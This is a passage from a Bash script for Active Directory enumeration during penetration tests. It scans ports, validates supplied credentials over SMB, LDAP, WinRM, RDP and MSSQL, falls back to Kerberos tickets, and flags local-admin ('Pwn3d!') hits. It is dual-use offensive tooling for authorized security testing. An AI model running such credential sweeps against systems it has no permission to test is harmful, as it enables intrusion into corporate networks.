#!/usr/bin/env bash
# ad_enum.bash — Active Directory Enumeration Script (Kali/Linux)
# Usage: ./ad_enum.bash -d <DOMAIN> -u <USER> -p <PASS> -dc-ip <DC_IP> [OPTIONS]

# ─── Colors ──────────────────────────────────────────────────────────────────
RED='\033[0;31m'; YEL='\033[1;33m'; GRN='\033[0;32m'
MAG='\033[0;35m'; CYN='\033[0;36m'; BOLD='\033[1m'; DIM='\033[2m'; NC='\033[0m'
SEP='══════════════════════════════════════════════════════════════════════════'

# ─── Globals ─────────────────────────────────────────────────────────────────
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
declare -a RESULTS=()
AUTH_OK=0
SKIP_COERCER=0
NXC=""
DOMAIN="" AD_USER="" AD_PASS="" DC_IP="" TARGET_IP=""
SUBNET="" ATTACKER_IP="" NTLM_HASH="" OUTDIR=""
DC_BASE="" DOMAIN_SHORT="" DC_FQDN="" NOPAC_SCANNER=""
PWNED_HOST=""    # first host where we got local admin (Pwn3d!); fills summary next-steps.
CONSTRAINED_ACCT="" CONSTRAINED_SPN=""  # parsed from findDelegation for the getST hint.
ADCS_CA="" ADCS_TEMPLATE="" MSSQL_HOST="" GPP_CPASS=""  # parsed for summary next-steps.
LOGFILE=""       # full transcript log (set in setup_dirs); captures everything printed.
LOGGER_PID=""    # PID of the tee/sed transcript logger; _on_int must NOT kill it.
_LAST_INT=0      # timestamp of last Ctrl+C, for the skip-step / double-tap-to-quit trap.
USE_KERBEROS=0   # system/netexec tools (nxc, smbclient, smbmap, ldapsearch, rpcclient,
                 # noPac) MUST use -k. Set to 1 ONLY on genuine fallback: NTLM/password
                 # rejected on LDAP and Kerberos is the only working path in.
KRB_TGT=0        # a TGT/ccache is available. Set whenever _obtain_tgt succeeds, even when
                 # password/NTLM works. Impacket tools (GetUserSPNs/GetNPUsers/findDelegation/
                 # getST/wmiexec, certipy) use the ticket (-k -no-pass) whenever this is 1.
KRB5CCNAME=""
RERUN_FROM=""    # -R <prior_outdir>: rerun mode. Skips domain-wide checks that don't
                 # depend on which valid credential ran them (DNS, network discovery,
                 # password policy, users/groups/computers, SPN enum, enum4linux,
                 # BloodHound, kerberoasting/AS-REP, SYSVOL/GPP, delegation/MAQ, vuln
                 # probes, NoPac) — their old output stays in <prior_outdir>, nothing
                 # is copied into this run's OUTDIR. Credential-specific checks (auth
                 # validation, LAPS, shares, ADCS, MSSQL, user-access sweep, spidering,
                 # content hunt) always re-run and write fresh output here. See
                 # _rerun_skip / _rerun_recover_globals.
PIVOT_SAFE=0     # -P: throttle nmap scans for fragile tunnels (ligolo-ng, chisel, sshuttle).
                 # -T4's default parallel-probe burst can starve a single-TCP-connection
                 # multiplexed tunnel's keepalive (e.g. ligolo-ng's yamux heartbeat),
                 # making the WHOLE tunnel drop mid-scan even though the link is fine.
                 # Set NMAP_OPTS below; used by check_credentials' port pre-scan and
                 # check_network's ping sweep/port scan — the only two spots that fire
                 # bursts of parallel probes at once.
declare -a NMAP_OPTS=(-T4 --max-retries 2)

# ─── PATH normalisation — restore tool paths lost when run under sudo ─────────
# sudo replaces PATH with a minimal secure_path, hiding tools installed in
# ~/.local/bin, ~/go/bin, etc.  We rebuild it two ways:
#   1. Via SUDO_USER — adds the calling user's own directories explicitly.
#   2. Glob scan    — walks every /home/*/go/bin and /home/*/.local/bin so the
#                     fix works even if SUDO_USER is unset or wrong.
if [[ $EUID -eq 0 ]]; then
    if [[ -n "${SUDO_USER:-}" ]]; then
        _caller_home=$(getent passwd "$SUDO_USER" | cut -d: -f6)
        [[ -n "$_caller_home" ]] && \
            export PATH="${PATH}:${_caller_home}/go/bin:${_caller_home}/.local/bin"
        unset _caller_home
    fi
    for _h in /home/*/; do
        [[ -d "${_h}go/bin"     ]] && export PATH="${PATH}:${_h}go/bin"
        [[ -d "${_h}.local/bin" ]] && export PATH="${PATH}:${_h}.local/bin"
    done
    export PATH="${PATH}:/usr/local/go/bin:/opt/kerbrute"
    unset _h
fi

# ─── Output helpers ──────────────────────────────────────────────────────────
section() { echo -e "\n${CYN}${BOLD}${SEP}${NC}"; echo -e "${CYN}${BOLD}  $*${NC}"; echo -e "${CYN}${SEP}${NC}"; }
found()   { echo -e "  ${RED}${BOLD}[!]${NC} $*"; }
invest()  { echo -e "  ${YEL}[?]${NC} $*"; }
ok()      { echo -e "  ${GRN}[-]${NC} $*"; }
info()    { echo -e "  ${CYN}[*]${NC} $*"; }
cmderr()  { echo -e "  ${MAG}[X]${NC} $*"; }
# cmd() writes directly to /dev/tty so it never leaks into pipes or tee'd files
# cmd() echoes the exact command so it can be copy-pasted / re-run (e.g. for report
# screenshots). It goes to stdout so it is captured in the full transcript log in order;
# colors show on screen and are stripped from the log file (see setup_dirs).
cmd()     { echo -e "\033[1;35m  [CMD] \$ $*\033[0m"; }
result()  { RESULTS+=("$1|$2|$3|$4"); }
check_tool() { command -v "$1" &>/dev/null && return 0; cmderr "Tool '$1' not found — skipping"; return 1; }
# Returns the real auth flag string (passwords/hashes shown in full for copy-paste)
_auth_show() {
    if [[ $USE_KERBEROS -eq 1 ]]; then printf -- '-k'
    elif [[ -n "$NTLM_HASH" ]]; then printf -- '-H %s' "$NTLM_HASH"
    else printf -- "-p '%s'" "$AD_PASS"; fi
}
warn_block() {
    # Big red warning box. Usage: warn_block "TITLE" "line1" "line2" ...
    local title="$1"; shift
    echo -e "\n${RED}${BOLD}"
    echo    "  ╔══════════════════════════════════════════════════════════════════════╗"
    printf  "  ║  %-66s  ║\n" "!!! ${title} !!!"
    echo    "  ╠══════════════════════════════════════════════════════════════════════╣"
    for line in "$@"; do
        printf "  ║  %-66s  ║\n" "$line"
    done
    echo -e "  ╚══════════════════════════════════════════════════════════════════════╝${NC}\n"
}

# ─── Ctrl+C handling ─────────────────────────────────────────────────────────
# One Ctrl+C kills the current step (external command) and the script continues to the
# next check — because this trap handler returns without exiting, bash resumes after the
# interrupted command. A second Ctrl+C within 2s aborts the whole run. (The transcript
# logger ignores INT, so skipping a step never kills logging — see setup_dirs.)
# Recursively SIGTERM a process and all of its descendants (children first), so killing
# a step that runs a subshell pipeline ( prog | tee ) takes down prog and tee too and
# doesn't leave orphans behind.
_kill_tree() {
    local p="$1" c
    for c in $(pgrep -P "$p" 2>/dev/null); do _kill_tree "$c"; done
    kill -TERM "$p" 2>/dev/null
}

# Kill every direct child of the script (and its tree) EXCEPT the transcript logger —
# this is what makes a single Ctrl+C actually end the current step even when it's a
# program that swallows SIGINT (e.g. python blocked in a threaded socket recv, as
# bloodhound/impacket do over a stalled tunnel).
_skip_current_step() {
    local kid cmdname
    for kid in $(pgrep -P $$ 2>/dev/null); do
        [[ -n "$LOGGER_PID" && "$kid" == "$LOGGER_PID" ]] && continue
        cmdname=$(cat "/proc/$kid/comm" 2>/dev/null)
        # Belt-and-suspenders in case LOGGER_PID wasn't captured: never kill the logger.
        [[ "$cmdname" == tee || "$cmdname" == sed ]] && continue
        _kill_tree "$kid"
    done
}

_on_int() {
    local now; now=$(date +%s)
    if (( now - _LAST_INT <= 2 )); then
        echo -e "\n${RED}${BOLD}  [!] Second Ctrl+C — aborting run.${NC}"
        _skip_current_step
        exit 130
    fi
    _LAST_INT=$now
    echo -e "\n${YEL}${BOLD}  [!] Ctrl+C — killing current step and continuing. Press Ctrl+C again within 2s to quit.${NC}"
    _skip_current_step
}

# ─── Usage ───────────────────────────────────────────────────────────────────
usage() {
    cat <<EOF
${BOLD}Active Directory Enumeration Script${NC}

${BOLD}Usage:${NC}
  $0 -d <DOMAIN> -u <USER> -p <PASS> -dc-ip <DC_IP> [OPTIONS]

${BOLD}Required:${NC}
  -d DOMAIN       Full domain name (e.g. corp.local)
  -u USER         Domain username
  -p PASS         Password (quote if special chars)
  -dc-ip DC_IP    Domain Controller IP

${BOLD}Optional:${NC}
  -t TARGET_IP    Target for credential testing (default: DC_IP)
  -s SUBNET       Subnet for host discovery (e.g. 192.168.1.0/24)
  -a ATTACKER_IP  Your Kali IP (for relay/coercion hints)
  -H NTLM_HASH    NT hash instead of password (:NThash or NThash)
  -o OUTDIR       Output directory (default: ./ad_enum_<timestamp>)
  -R PRIOR_OUTDIR Rerun mode — reuse domain-wide results already captured in
                  PRIOR_OUTDIR instead of re-enumerating them (DNS, network
                  discovery, password policy, users/groups/computers, SPN enum,
                  enum4linux, BloodHound, kerberoasting/AS-REP, SYSVOL/GPP,
                  delegation/MAQ, vuln probes, NoPac — those don't depend on which
                  valid credential ran them). Nothing is copied — their output
                  stays in PRIOR_OUTDIR; only checks that actually run write into
                  this run's OUTDIR. Everything that DOES depend on the credential still
                  runs in full: auth validation, LAPS, shares, ADCS, MSSQL, the
                  user-access sweep, spidering, content hunt. Use this to check
                  what a second/third credential adds without redoing the rest.
  -C              Skip coercer scan (default: run if coercer found)
  -P              Pivot-safe nmap timing (-T2 --max-retries 1 --scan-delay 300ms instead
                  of -T4 --max-retries 2). Use this when running through a fragile
                  single-connection tunnel (ligolo-ng, chisel, sshuttle, a double pivot)
                  — -T4's burst of parallel probes can starve the tunnel's keepalive
                  and drop the whole session mid-scan.
  -h              Show this help

${BOLD}Examples:${NC}
  $0 -d corp.local -u alice -p 'Pass123!' -dc-ip 192.168.1.10
  $0 -d corp.local -u alice -p 'Pass123!' -dc-ip 192.168.1.10 -t 192.168.1.50 -s 192.168.1.0/24
  $0 -d corp.local -u alice -H 'aad3b435b51404ee:5f4dcc3b5aa765d6' -dc-ip 192.168.1.10
  $0 -d corp.local -u bob -p 'Pass456!' -dc-ip 192.168.1.10 -R ./ad_enum_20261022_101500
EOF
    exit 0
}

# ─── Argument parsing ────────────────────────────────────────────────────────
# A manual while/case/shift loop, NOT getopts — getopts only parses single-character
# short options, and -dc-ip (matching impacket's own flag spelling, e.g.
# impacket-getTGT ... -dc-ip) is multi-character. Mirrors the flag-parsing style
# enum.sh already uses for the same reason.
parse_args() {
    while [[ $# -gt 0 ]]; do
        case "$1" in
            -d)  shift; DOMAIN="${1:-}" ;;
            -u)  shift; AD_USER="${1:-}" ;;
            -p)  shift; AD_PASS="${1:-}" ;;
            -dc-ip) shift; DC_IP="${1:-}" ;;
            -t)  shift; TARGET_IP="${1:-}" ;;
            -s)  shift; SUBNET="${1:-}" ;;
            -a)  shift; ATTACKER_IP="${1:-}" ;;
            -H)  shift; NTLM_HASH="${1:-}" ;;
            -o)  shift; OUTDIR="${1:-}" ;;
            -R)  shift; RERUN_FROM="${1:-}" ;;
            -C)  SKIP_COERCER=1 ;;
            -P)  PIVOT_SAFE=1 ;;
            -h|--help) usage ;;
            *) echo "Unknown option: $1"; usage ;;
        esac
        shift
    done

    [[ -z "$DOMAIN"  ]] && { echo "ERROR: -d DOMAIN is required"; exit 1; }
    [[ -z "$AD_USER" ]] && { echo "ERROR: -u USER is required";   exit 1; }
    [[ -z "$DC_IP"   ]] && { echo "ERROR: -dc-ip DC_IP is required"; exit 1; }
    [[ -z "$AD_PASS" && -z "$NTLM_HASH" ]] && { echo "ERROR: -p PASS or -H HASH required"; exit 1; }

    [[ -z "$TARGET_IP" ]] && TARGET_IP="$DC_IP"
    [[ -z "$OUTDIR"    ]] && OUTDIR="./ad_enum_$(date +%Y%m%d_%H%M%S)"

    # Rerun mode — validate the prior-run directory up front (fail fast, before any
    # enumeration starts) and resolve it to an absolute path so it survives cd's.
    if [[ -n "$RERUN_FROM" ]]; then
        [[ -d "$RERUN_FROM" ]] || { echo "ERROR: -R rerun directory not found: $RERUN_FROM"; exit 1; }
        RERUN_FROM="$(realpath "$RERUN_FROM")"
    fi

    # Strip leading colon from hash if present
    NTLM_HASH="${NTLM_HASH#:}"

    # -P: swap the default aggressive nmap timing for a throttled one — see PIVOT_SAFE
    # comment at top of file for why -T4's probe bursts can drop a multiplexed tunnel.
    if [[ $PIVOT_SAFE -eq 1 ]]; then
        NMAP_OPTS=(-T2 --max-retries 1 --scan-delay 300ms)
    fi

    # Derive domain components
    DC_BASE="dc=$(echo "$DOMAIN" | sed 's/\./,dc=/g')"
    DOMAIN_SHORT=$(echo "$DOMAIN" | cut -d. -f1 | tr '[:lower:]' '[:upper:]')

    # Find nxc binary
    for _b in nxc netexec crackmapexec; do
        command -v "$_b" &>/dev/null && { NXC="$_b"; break; }
    done
    NXC="${NXC:-nxc}"
}

# ─── Setup ───────────────────────────────────────────────────────────────────
setup_dirs() {
    mkdir -p "${OUTDIR}"/{00-validation,01-network,02-ldap,03-bloodhound,04-credentials,05-shares/netlogon_scripts,05-shares/spider,06-adcs,07-delegation,08-quick-wins}
    # Resolve to absolute path so subshells that cd elsewhere still find files
    OUTDIR="$(realpath "${OUTDIR}")"
    # Full transcript: copy every byte printed to the screen into full_output.log.
    # tee keeps colors on the terminal; the sed branch strips ANSI so the log is a
    # clean, greppable record of every command + its output — rerun anything later
    # for report screenshots. cmd() lines land here in order (plain '[CMD] $ ...').
    LOGFILE="${OUTDIR}/full_output.log"
    # `trap '' INT; exec` makes the tee/sed logger ignore Ctrl+C (ignored dispositions
    # survive exec), so the skip-a-step SIGINT trap below can't kill the transcript logger.
    exec > >(trap '' INT; exec tee >(trap '' INT; exec sed -u 's/\x1b\[[0-9;]*m//g' > "$LOGFILE")) 2>&1
    # Record the logger's PID (bash sets $! for the process substitution) so the Ctrl+C
    # skip handler can kill a hung step's processes without killing the transcript logger.
    LOGGER_PID=$!
    info "Output directory: ${OUTDIR}"
    info "Full transcript logging to: ${LOGFILE}"
}

# ─── Banner ──────────────────────────────────────────────────────────────────
print_banner() {
    echo -e "\n${BOLD}${CYN}${SEP}${NC}"
    echo -e "${BOLD}${CYN}  Active Directory Enumeration Script${NC}"
    echo -e "  Domain : ${BOLD}${DOMAIN}${NC}    DC: ${DC_IP}    Target: ${TARGET_IP}"
    echo -e "  User   : ${BOLD}${DOMAIN_SHORT}\\\\${AD_USER}${NC}"
    [[ -n "$SUBNET"      ]] && echo -e "  Subnet : ${SUBNET}"
    [[ -n "$ATTACKER_IP" ]] && echo -e "  Attacker: ${ATTACKER_IP}"
    [[ -n "$RERUN_FROM"  ]] && echo -e "  ${YEL}Rerun mode:${NC} reusing domain-wide results from ${RERUN_FROM}"
    [[ $PIVOT_SAFE -eq 1 ]] && echo -e "  ${YEL}Pivot-safe mode:${NC} nmap throttled (${NMAP_OPTS[*]}) for a fragile tunnel"
    echo -e "${BOLD}${CYN}${SEP}${NC}\n"
}

# ─── Tool check ──────────────────────────────────────────────────────────────
check_tools() {
    section "Tool Availability Check"
    local req=(ldapsearch rpcclient smbclient smbmap nmap impacket-getTGT
               impacket-GetUserSPNs impacket-GetNPUsers impacket-findDelegation)
    local opt=(bloodhound-ce-python certipy-ad coercer kerbrute sshpass xfreerdp3 enum4linux-ng)

    ok "nxc binary: ${NXC}"
    for t in "${req[@]}"; do
        command -v "$t" &>/dev/null && ok "$t" || cmderr "$t not found (required)"
    done
    for t in "${opt[@]}"; do
        command -v "$t" &>/dev/null && ok "$t" || invest "$t not found (optional)"
    done

    NOPAC_SCANNER=""
    for p in "${NOPAC_PATH:-__none__}" "${SCRIPT_DIR}/noPac/scanner.py" "${HOME}/tools/noPac/scanner.py" "./scanner.py"; do
        [[ -f "$p" ]] && { NOPAC_SCANNER="$p"; ok "NoPac scanner: $p"; break; }
    done
    [[ -z "$NOPAC_SCANNER" ]] && invest "NoPac scanner not found — set NOPAC_PATH env var or place noPac/ beside this script"
}

# ─── NXC auth helper ─────────────────────────────────────────────────────────
_nxc_test() {
    local proto="$1" host="$2" outfile="$3"
    # Kerberos LDAP requires FQDN so the SPN in the ticket matches the target
    if [[ $USE_KERBEROS -eq 1 && "$proto" == ldap* && -n "$DC_FQDN" && "$DC_FQDN" != "$DC_IP" ]]; then
        host="$DC_FQDN"
    fi
    if [[ $USE_KERBEROS -eq 1 ]]; then
        cmd "$NXC $proto $host -u $AD_USER -k"
        KRB5CCNAME="$KRB5CCNAME" $NXC "$proto" "$host" -u "$AD_USER" -k 2>/dev/null | tee "$outfile"
    elif [[ -n "$NTLM_HASH" ]]; then
        cmd "$NXC $proto $host -u $AD_USER -H $NTLM_HASH"
        $NXC "$proto" "$host" -u "$AD_USER" -H "$NTLM_HASH" 2>/dev/null | tee "$outfile"
    else
        cmd "$NXC $proto $host -u $AD_USER -p '$AD_PASS'"
        $NXC "$proto" "$host" -u "$AD_USER" -p "$AD_PASS" 2>/dev/null | tee "$outfile"
    fi
    grep -qE '\[\+\]' "$outfile" 2>/dev/null
}

# ─── Port open check (against pre-scan file) ─────────────────────────────────
_popen() { grep -qE "^$1/tcp\s+open" "$2" 2>/dev/null; }

# ─── Kerberos TGT acquisition ─────────────────────────────────────────────────
_obtain_tgt() {
    local ccache="${OUTDIR}/00-validation/${AD_USER}.ccache"
    info "Attempting to obtain Kerberos TGT..."
    if [[ -n "$AD_PASS" ]]; then
        cmd "impacket-getTGT ${DOMAIN}/${AD_USER}:${AD_PASS} -dc-ip ${DC_IP}"
        impacket-getTGT "${DOMAIN}/${AD_USER}:${AD_PASS}" -dc-ip "${DC_IP}" \
            2>/dev/null | tee "${OUTDIR}/00-validation/tgt_test.txt"
    else
        cmd "impacket-getTGT ${DOMAIN}/${AD_USER} -hashes :${NTLM_HASH} -dc-ip ${DC_IP}"
        impacket-getTGT "${DOMAIN}/${AD_USER}" -hashes ":${NTLM_HASH}" -dc-ip "${DC_IP}" \
            2>/dev/null | tee "${OUTDIR}/00-validation/tgt_test.txt"
    fi
    local dropped; dropped=$(find . -maxdepth 1 -name "${AD_USER}.ccache" 2>/dev/null | head -1)
    if [[ -n "$dropped" ]]; then
        mv "$dropped" "$ccache" 2>/dev/null || true
    fi
    if [[ -f "$ccache" ]]; then
        KRB5CCNAME="$(realpath "$ccache" 2>/dev/null || echo "$ccache")"
        export KRB5CCNAME
        KRB_TGT=1
        ok "TGT obtained — ticket available for impacket tools (ccache: ${KRB5CCNAME})"
        if command -v klist &>/dev/null; then
            klist "$ccache" 2>/dev/null | grep -E "(Credentials|Principal|Valid|Flags|Service)" \
                | while IFS= read -r l; do info "  ${l}"; done
        fi
        _configure_krb5
        return 0
    fi
    cmderr "Failed to obtain TGT — Kerberos fallback unavailable"
    return 1
}

# ─── Write /etc/krb5.conf so system Kerberos libs (smbclient, smbmap, ldapsearch GSSAPI) ─
# can find the KDC. impacket has its own Kerberos stack and doesn't need this,
# but all other tools rely on MIT krb5 which reads this file.
_configure_krb5() {
    local realm="${DOMAIN^^}"
    local kdc="${DC_FQDN:-${DC_IP}}"
    local conf="/etc/krb5.conf"

    info "Writing ${conf} (realm=${realm}, kdc=${kdc})..."
    local content
    content="[libdefaults]
    default_realm = ${realm}
    dns_lookup_realm = false
    dns_lookup_kdc = false
    ticket_lifetime = 24h
    renew_lifetime = 7d
    forwardable = true
    rdns = false
    no_addresses = true

[realms]
    ${realm} = {
        kdc = ${kdc}
        admin_server = ${kdc}
    }

[domain_realm]
    .${DOMAIN,,} = ${realm}
    ${DOMAIN,,} = ${realm}"

    # Snapshot an existing krb5.conf into THIS run's OUTDIR before overwriting it (once
    # per run — the "already exists" check is scoped to OUTDIR, which is fresh per run,
    # not a single shared /etc path). A single shared backup file only stays correct if
    # the operator restores-and-deletes it between every engagement, which doesn't happen
    # in practice: a second engagement run without a restore in between silently clobbers
    # krb5.conf with no backup of the first engagement's config, leaving the shared file
    # holding whatever predated the FIRST engagement ever run on the box — stale, often
    # showing some unrelated prior engagement's realm. Per-OUTDIR snapshotting can't go
    # stale this way since every run gets its own.
    if [[ -f "$conf" && ! -f "${OUTDIR}/00-validation/krb5.conf.orig" ]]; then
        cp "$conf" "${OUTDIR}/00-validation/krb5.conf.orig" 2>/dev/null \
            && ok "Snapshotted existing ${conf} → ${OUTDIR}/00-validation/krb5.conf.orig (restore with: sudo cp ${OUTDIR}/00-validation/krb5.conf.orig ${conf})"
    fi

    if echo "$content" | sudo tee "$conf" >/dev/null 2>&1; then
        ok "${conf} updated — system Kerberos tools (smbclient, smbmap, ldapsearch) can now use tickets"
    else
        cmderr "Could not write ${conf} — smbclient/smbmap/ldapsearch GSSAPI may fail (run as root or with sudo)"
    fi
}

# ─── ldapsearch wrapper — handles simple bind or GSSAPI transparently ─────────
_ldapsearch() {
    # Prefer a password simple bind (works reliably; GSSAPI ldapsearch often returns
    # binary/garbage). Fall back to GSSAPI only when we have a ticket but no password
    # (pure hash+TGT, or Kerberos-only fallback).
    if [[ -n "$AD_PASS" ]]; then
        cmd "ldapsearch -x -H ldap://${DC_IP} -D ${AD_USER}@${DOMAIN} -w '${AD_PASS}' $*"
        ldapsearch -x -H "ldap://${DC_IP}" -D "${AD_USER}@${DOMAIN}" -w "${AD_PASS}" "$@"
    elif [[ $KRB_TGT -eq 1 ]]; then
        cmd "ldapsearch -Y GSSAPI -H ldap://${DC_FQDN:-${DC_IP}} $*"
        ldapsearch -Y GSSAPI -H "ldap://${DC_FQDN:-${DC_IP}}" "$@"
    fi
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP A — VALIDATION & DISCOVERY
# ════════════════════════════════════════════════════════════════════════════

check_credentials() {
    section "1. Credential Validation"
    local vdir="${OUTDIR}/00-validation"
    local any_ok=0
    local tports="${vdir}/target_ports.txt"
    local dcports

    # ── Port pre-scan — gate all protocol tests on actual open ports ──
    # Port state is a HOST property, not a credential property: whether 445/1433/5985
    # etc. are open on TARGET_IP doesn't change between a -R rerun with a different
    # user/pass. So on a rerun, reuse the prior run's scan instead of re-running nmap —
    # faster, and sidesteps re-risking the clock-step/nmap timing race documented on
    # _sync_clock_to_dc (a rerun is well past preflight's clock sync by the time this
    # runs, but there's no reason to redo work that can't have changed). Guarded by
    # grepping the prior file for THIS run's IP, so a stale file from a different -t
    # target never gets reused silently.
    local prior_tports="${RERUN_FROM}/00-validation/target_ports.txt"
    if [[ -n "$RERUN_FROM" && -s "$prior_tports" ]] \
        && grep -q "Nmap scan report for ${TARGET_IP}" "$prior_tports" 2>/dev/null; then
        info "Reusing port pre-scan on ${TARGET_IP} from prior run (ports aren't credential-specific)"
        cp "$prior_tports" "$tports"
        cat "$tports"
    else
        info "Port pre-scan on ${TARGET_IP}..."
        cmd "nmap -n -Pn --open ${NMAP_OPTS[*]} --host-timeout 60s -p 21,22,135,389,445,1433,2049,3389,5900,5985 ${TARGET_IP}"
        nmap -n -Pn --open "${NMAP_OPTS[@]}" --host-timeout 60s \
            -p 21,22,135,389,445,1433,2049,3389,5900,5985 \
            "${TARGET_IP}" 2>/dev/null | tee "$tports"
    fi

    if [[ "$TARGET_IP" != "$DC_IP" ]]; then
        dcports="${vdir}/dc_ports.txt"
        local prior_dcports="${RERUN_FROM}/00-validation/dc_ports.txt"
        if [[ -n "$RERUN_FROM" && -s "$prior_dcports" ]] \
            && grep -q "Nmap scan report for ${DC_IP}" "$prior_dcports" 2>/dev/null; then
            info "Reusing port pre-scan on DC (${DC_IP}) from prior run"
            cp "$prior_dcports" "$dcports"
            cat "$dcports"
        else
            info "Port pre-scan on DC (${DC_IP})..."
            cmd "nmap -n -Pn --open ${NMAP_OPTS[*]} --host-timeout 60s -p 389,88 ${DC_IP}"
            nmap -n -Pn --open "${NMAP_OPTS[@]}" --host-timeout 60s -p 389,88 "${DC_IP}" 2>/dev/null | tee "$dcports"
        fi
    else
        dcports="$tports"
    fi

    # ── SMB ──
    if _popen 445 "$tports"; then
        info "Testing SMB on ${TARGET_IP}..."
        _nxc_test smb "$TARGET_IP" "${vdir}/smb_nxc.txt" && { found "SMB auth success on ${TARGET_IP}"; any_ok=1; }
        grep -qE '\(Pwn3d!\)' "${vdir}/smb_nxc.txt" 2>/dev/null && {
            found "Pwn3d! via SMB on ${TARGET_IP}"
            PWNED_HOST="${PWNED_HOST:-$TARGET_IP}"
            result "1" "Credential Validation" "VULNERABLE" "Pwn3d! via SMB on ${TARGET_IP}"
        }
        if [[ $USE_KERBEROS -eq 1 ]]; then
            cmd "smbclient -k -L //${TARGET_IP}/ -U ${AD_USER}"
            KRB5CCNAME="$KRB5CCNAME" smbclient -k -L "//${TARGET_IP}/" -U "${AD_USER}" \
                2>/dev/null | tee "${vdir}/smb_fallback.txt"
        elif [[ -n "$NTLM_HASH" ]]; then
            cmd "smbclient -L //${TARGET_IP}/ -U ${AD_USER}%${NTLM_HASH} --pw-nt-hash"
            smbclient -L "//${TARGET_IP}/" -U "${AD_USER}%${NTLM_HASH}" --pw-nt-hash \
                2>/dev/null | tee "${vdir}/smb_fallback.txt"
        else
            cmd "smbclient -L //${TARGET_IP}/ -U ${AD_USER}%${AD_PASS}"
            smbclient -L "//${TARGET_IP}/" -U "${AD_USER}%${AD_PASS}" \
                2>/dev/null | tee "${vdir}/smb_fallback.txt"
        fi
        grep -q "Sharename" "${vdir}/smb_fallback.txt" 2>/dev/null && any_ok=1
    else
        ok "SMB (445) not open on ${TARGET_IP} — skipping"
    fi

    # ── LDAP (always DC_IP) ──
    if _popen 389 "$dcports"; then
        info "Testing LDAP on ${DC_IP}..."
        _nxc_test ldap "$DC_IP" "${vdir}/ldap_nxc.txt" && { found "LDAP auth success on ${DC_IP}"; AUTH_OK=1; any_ok=1; }

        # Detect NTLM-blocked environments and switch to Kerberos
        if grep -qiE "(STATUS_NOT_SUPPORTED|NTLM.*not supported|KDC_ERR_PREAUTH)" "${vdir}/ldap_nxc.txt" 2>/dev/null \
           || ( [[ $AUTH_OK -eq 0 ]] && grep -qiE "(\[-\]|\[X\])" "${vdir}/ldap_nxc.txt" 2>/dev/null ); then
            invest "NTLM auth rejected on LDAP — attempting Kerberos fallback..."
            if _obtain_tgt; then
                # Password/NTLM was rejected on LDAP — Kerberos is now the only way in,
                # so force system/netexec tools onto -k (not just impacket).
                USE_KERBEROS=1
                _nxc_test ldap "$DC_IP" "${vdir}/ldap_nxc_krb.txt" && {
                    found "LDAP auth success via Kerberos on ${DC_IP}"
                    AUTH_OK=1; any_ok=1
                }
            fi
        fi

        if [[ $USE_KERBEROS -eq 1 ]]; then
            cmd "ldapsearch -Y GSSAPI -H ldap://${DC_FQDN:-${DC_IP}} -b ${DC_BASE} '(objectClass=domain)' dn"
            ldapsearch -Y GSSAPI -H "ldap://${DC_FQDN:-${DC_IP}}" \
                -b "${DC_BASE}" "(objectClass=domain)" dn 2>/dev/null | head -10 | tee "${vdir}/ldap_fallback.txt"
        elif [[ -n "$AD_PASS" ]]; then
            cmd "ldapsearch -x -H ldap://${DC_IP} -D ${AD_USER}@${DOMAIN} -w '${AD_PASS}' -b ${DC_BASE} '(objectClass=domain)' dn"
            ldapsearch -x -H "ldap://${DC_IP}" -D "${AD_USER}@${DOMAIN}" -w "${AD_PASS}" \
                -b "${DC_BASE}" "(objectClass=domain)" dn 2>/dev/null | head -10 | tee "${vdir}/ldap_fallback.txt"
        fi
        grep -q "dn:" "${vdir}/ldap_fallback.txt" 2>/dev/null && { AUTH_OK=1; any_ok=1; }
    else
        ok "LDAP (389) not open on ${DC_IP} — skipping"
    fi

    # ── WinRM ──
    if _popen 5985 "$tports"; then
        info "Testing WinRM on ${TARGET_IP}..."
        _nxc_test winrm "$TARGET_IP" "${vdir}/winrm_nxc.txt" && { found "WinRM auth success on ${TARGET_IP}"; any_ok=1; }
        grep -qE '\(Pwn3d!\)' "${vdir}/winrm_nxc.txt" 2>/dev/null && {
            found "Pwn3d! via WinRM on ${TARGET_IP}"
            PWNED_HOST="${PWNED_HOST:-$TARGET_IP}"
            result "1" "Credential Validation" "VULNERABLE" "Pwn3d! via WinRM on ${TARGET_IP}"
        }
        local winrm_code
        cmd "curl -s -o /dev/null -w '%{http_code}' --ntlm -u ${AD_USER}:'${AD_PASS:-notset}' http://${TARGET_IP}:5985/wsman"
        winrm_code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 \
            --ntlm -u "${AD_USER}:${AD_PASS:-notset}" "http://${TARGET_IP}:5985/wsman" 2>/dev/null)
        echo "WinRM HTTP: ${winrm_code}" | tee "${vdir}/winrm_fallback.txt"
        [[ "$winrm_code" == "200" ]] && any_ok=1
    else
        ok "WinRM (5985) not open on ${TARGET_IP} — skipping"
    fi

    # ── RDP ──
    if _popen 3389 "$tports"; then
        info "Testing RDP on ${TARGET_IP}..."
        _nxc_test rdp "$TARGET_IP" "${vdir}/rdp_nxc.txt" && { found "RDP auth success on ${TARGET_IP}"; any_ok=1; }
        if command -v xfreerdp3 &>/dev/null && [[ -n "$AD_PASS" ]]; then
            cmd "xfreerdp3 /u:${AD_USER} /p:'${AD_PASS}' /d:${DOMAIN} /v:${TARGET_IP} /cert-ignore +auth-only"
            xfreerdp3 /u:"${AD_USER}" /p:"${AD_PASS}" /d:"${DOMAIN}" /v:"${TARGET_IP}" \
                /cert-ignore +auth-only 2>&1 | head -5 | tee "${vdir}/rdp_fallback.txt" || true
            grep -qi "Authentication only" "${vdir}/rdp_fallback.txt" 2>/dev/null && any_ok=1
        fi
    else
        ok "RDP (3389) not open on ${TARGET_IP} — skipping"
    fi

    # ── MSSQL ──
    if _popen 1433 "$tports"; then
        info "Testing MSSQL on ${TARGET_IP}..."
        _nxc_test mssql "$TARGET_IP" "${vdir}/mssql_nxc.txt" && { found "MSSQL auth success on ${TARGET_IP}"; any_ok=1; }
        if [[ -n "$AD_PASS" ]]; then
            cmd "impacket-mssqlclient ${DOMAIN}/${AD_USER}:'${AD_PASS}'@${TARGET_IP} -windows-auth"
            echo "exit" | timeout 10 impacket-mssqlclient \
                "${DOMAIN}/${AD_USER}:${AD_PASS}@${TARGET_IP}" -windows-auth \
                2>&1 | head -8 | tee "${vdir}/mssql_fallback.txt" || true
            grep -qiE "(Authenticated|SQL .*>)" "${vdir}/mssql_fallback.txt" 2>/dev/null && any_ok=1
        fi
    else
